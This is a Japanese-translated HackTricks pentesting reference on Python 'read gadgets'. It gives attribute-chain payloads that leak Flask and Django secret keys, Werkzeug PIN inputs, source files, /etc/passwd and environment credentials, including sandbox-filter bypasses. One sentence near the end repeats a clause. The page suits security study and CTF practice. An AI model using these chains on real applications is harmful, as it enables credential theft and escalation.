# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python内部読み取りガジェット

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本情報

[**Pythonのフォーマット文字列**](bypass-python-sandboxes/index.html#python-format-string)や[**クラス汚染**](class-pollution-pythons-prototype-pollution.md)などのさまざまな脆弱性を利用すると、**Python内部のデータを読み取れるものの、コードを実行することはできない**場合があります。そのため、ペンテスターはこうした読み取り権限を最大限に活用して、**機密性の高い権限を取得し、脆弱性を悪用して権限を昇格させる**必要があります。

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask - シークレットキーの読み取り

Flaskアプリケーションのメインページには、おそらくこの**シークレットが設定されている**グローバルオブジェクト **`app`** があります。

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

この場合、[**Pythonサンドボックスのバイパスページ**](bypass-python-sandboxes/index.html)にある、**グローバルオブジェクトにアクセス**するための任意のガジェットを使うだけで、このオブジェクトにアクセスできます。

**脆弱性が別のPythonファイルにある**場合は、ファイルをたどってメインファイルに到達するガジェットが必要です。そうすれば、グローバルオブジェクト`app.secret_key`に**アクセス**でき、このキーを知ることで[**権限を昇格**できます](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign)。

[こちらの解説記事](https://ctftime.org/writeup/36082)にあるようなペイロードです。<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

このペイロードを使って **`app.secret_key`を読み取ります**。元のバグで書き込みプリミティブも使える場合（たとえばクラス汚染）、同じ経路を使ってキーを置き換え、より高い権限を持つFlask Cookieに署名できます。

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug - machine_idとノードのuuid

[**こちらの解説記事にあるペイロード**](https://vozec.fr/writeups/tweedle-dum-dee/)を使うと、**machine_id**とノードの**uuid**にアクセスできます。これらは、[**WerkzeugのPINを生成**](../../network-services-pentesting/pentesting-web/werkzeug.md)して、**デバッグモードが有効**な場合にPythonコンソール`/console`へアクセスするために必要な**非公開情報**です。<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Webページで何らかの**エラー**を発生させると、**サーバー上の`app.py`のローカルパス**が表示され、**そのパスを確認できます**。

脆弱性が別のPythonファイルにある場合は、前述のFlaskの手法を使ってメインのPythonファイルにあるオブジェクトにアクセスしてください。

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEYと設定モジュール

アプリケーションの起動後、Djangoの設定オブジェクトは`sys.modules`にキャッシュされます。読み取りプリミティブだけでも、**`SECRET_KEY`**、フォールバックキー、データベースの認証情報、署名用ソルトを漏えいさせることができます。

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

脆弱なガジェットが別のモジュールにある場合は、まずグローバル変数をたどります。

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS`も現在の`SECRET_KEY`と同じくらい価値があります。キーのローテーション中も古い署名付き値の検証に使われるためです。<sup>[[1]](#references)</sup>また、`SESSION_ENGINE`と`SESSION_SERIALIZER`も漏えいさせれば、影響がCookieの偽造にとどまるのか、より深刻なのかをすばやく判断できます。Webへの影響については、[**Djangoのペンテストページ**](../../network-services-pentesting/pentesting-web/django.md)を確認してください。

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>モジュールローダーのガジェット - ソースコードとファイルの読み取り

読み込まれたPythonモジュールには通常`__loader__`が保持されています。ファイルベースのローダーは`get_source()`や`get_data()`を公開していることが多く、モジュールオブジェクトにはアクセスできても`open()`は使えない場合に最適な**読み取り専用プリミティブ**となります。

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

これは、**設定モジュール、ブループリント、ヘルパーファイル、隠しルート**をダンプし、APIキー、DSN、フラグのパス、追加のガジェットのエントリーポイントを見つけ出すのに非常に役立ちます。

サブクラスの列挙しかできない場合は、インデックスをハードコードせず、名前でローダーを検索してください。

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>ジェネレーター／コルーチンのフレーム内グローバル

ジェネレーター／コルーチンオブジェクトを作成または参照できる場合、そのフレームからは**関数の`__globals__`ガジェットを使わずに**グローバル変数が漏えいする可能性があります。これは、ダンダー名だけをブロックし、`gi_frame`、`ag_frame`、`cr_frame`、`f_globals`などのフレーム属性を見落としているフィルターに対して有効です。

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

フレームのグローバル変数を取得したら、ほかのガジェットと同じ手順で続けます（`sys.modules`、設定オブジェクト、`os.environ`など）。近年のサンドボックス脱出でこの手法が繰り返し見つかっているのは、`gi_frame`や`f_globals`がダンダー属性ではなく、単純な拒否リストをすり抜けることが多いためです。

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>読み込み済みモジュール経由の環境変数／クラウド認証情報

多くのjailでは、今でもどこかで`os`や`sys`をインポートしています。アクセス可能な関数の`__init__.__globals__`を悪用すれば、すでにインポート済みの`os`モジュールにアクセスし、APIトークン、クラウドキー、フラグを含む**環境変数**をダンプできます。

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

サブクラスのインデックスがフィルターされている場合は、ローダーを使ってください。

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

環境変数に含まれる情報は、多くの場合、読み取りから完全な侵害へ進むために必要な唯一の秘密情報です（クラウドIAMキー、データベースURL、署名キーなど）。

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicornのクラス汚染（CVE-2025-24370）

`django-unicorn`（[**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)、影響を受けるバージョン`<0.61.0`）では、細工したコンポーネントリクエストを通じて**クラス汚染**が可能でした。`__init__.__globals__`のようなプロパティパスからコンポーネントモジュールのグローバル変数やインポート済みモジュールにアクセスでき、アドバイザリではDjangoの`SECRET_KEY`や`os.environ`内の値を上書きする方法が示されています。読み取り専用のエクスプロイトではなく、<sup>[[5]](#references)</sup>別のバグによって同じオブジェクトグラフへの読み取りアクセスが可能な場合、コードを実行しなくても、これらのグローバル変数から設定情報や認証情報が漏れる可能性があります。

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>連鎖に使うガジェット集

近年のCTFやpyjailの研究では、属性アクセスとサブクラスの列挙だけで構成される、信頼性の高い読み取りチェーンが示されています。[**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker)のようなコミュニティ管理のリストには、オブジェクトから`__globals__`、`sys.modules`を経て機密データにたどり着くために組み合わせられる、最小限のガジェットが数百件掲載されています。<sup>[[2]](#references)</sup>サブクラスの生のインデックスよりも、**属性名に基づく検索**を優先してください。Pythonのバージョンや追加でインポートされたライブラリによって、`os._wrap_close`、`FileLoader`、`warnings.catch_warnings`などの位置が変わるためです。などの位置は、Pythonのバージョンや追加でインポートされたライブラリによって変わります。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Djangoの暗号署名に関するドキュメント](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – PythonサンドボックスのガジェットWiki](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / タスクマネージャー / 解説](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – FCSC 2023のWriteup](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Django-Unicornのクラス汚染の脆弱性：RCE、XSS、DoS、認証バイパスにつながる問題（GHSA-g9wf-5777-gq43）](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
